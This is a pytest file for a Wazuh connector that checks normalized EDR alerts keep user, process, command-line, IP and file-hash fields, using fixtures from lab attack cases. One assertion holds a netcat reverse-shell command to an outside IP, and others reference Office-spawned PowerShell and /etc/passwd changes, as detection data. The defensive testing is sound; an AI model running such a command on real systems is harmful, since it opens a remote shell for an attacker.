"""Alerts a Kavach EDR manager really raised keep who, what and where.

The fixture is its ``alerts.json`` for four of Kavach's own attack cases. Every
field asserted here was in the alert and in none of the 105 envelopes the
connector produced from that run.
"""

from __future__ import annotations

import json
from pathlib import Path

import pytest
from app.connectors.wazuh import WazuhConnector

FIXTURE = Path(__file__).parents[1] / "fixtures" / "kavach_alerts.jsonl"
NETCAT, OFFICE, LOGON, SHADOW = (json.loads(line) for line in FIXTURE.read_text(encoding="utf-8").splitlines())


def _normalize(source: dict) -> dict:
    return WazuhConnector("https://indexer.test", "u", "p").normalize({"_id": "doc-1", "_source": source})


def test_windows_process_event() -> None:
    event = _normalize(OFFICE)
    assert (event["user_domain"], event["username"]) == ("LAB", "analyst")
    assert event["process_name"] == "cmd.exe"
    assert event["process_path"] == r"C:\Windows\System32\cmd.exe"
    assert event["parent_process"] == "WINWORD.EXE"
    assert "powershell" in event["command_line"]
    assert event["sha256"] == "1" * 64


def test_linux_audit_event() -> None:
    event = _normalize(NETCAT)
    assert event["command_line"] == "nc -e /bin/sh 198.51.100.7 4444"
    assert (event["process_name"], event["process_id"]) == ("nc.traditional", "4242")
    assert event["description"].startswith("type=SYSCALL"), "a real log line is kept as it was"


def test_failed_logon_names_the_account_and_where_it_came_from() -> None:
    event = _normalize(LOGON)
    assert event["src_ip"] == "10.30.0.99"
    assert event["username"] == LOGON["data"]["win"]["eventdata"]["targetUserName"]


def test_description_is_a_sentence_when_the_log_is_a_json_document() -> None:
    event = _normalize(SHADOW)
    assert SHADOW["full_log"].startswith("{")
    assert event["description"].startswith("Ransomware preparation")
    assert "User analyst" in event["description"] and "eventdata" not in event["description"]


@pytest.mark.parametrize("address", ["127.0.0.1", "::1", "0.0.0.0", "-", "", "not an address", None])
def test_an_address_that_is_not_another_machine_is_left_out(address: str | None) -> None:
    assert "src_ip" not in _normalize({**NETCAT, "data": {"srcip": address}})


def test_file_integrity_event() -> None:
    fim = {"path": "/etc/passwd", "sha256_after": "ab" * 32, "md5_after": "cd" * 16}
    event = _normalize({"rule": {"level": 7, "description": "changed"}, "agent": {"name": "h"}, "syscheck": fim})
    assert (event["file_path"], event["sha256"], event["md5"]) == ("/etc/passwd", "ab" * 32, "cd" * 16)


@pytest.mark.parametrize("source", [{}, {"data": "text", "syscheck": None}, {"data": {"win": [], "audit": {"execve": "x"}}}])
def test_an_alert_without_detail_gains_no_keys(source: dict) -> None:
    event = _normalize({"rule": {"level": 7, "description": "x"}, **source})
    assert not {"username", "src_ip", "process_name", "command_line", "sha256", "file_path"} & set(event)
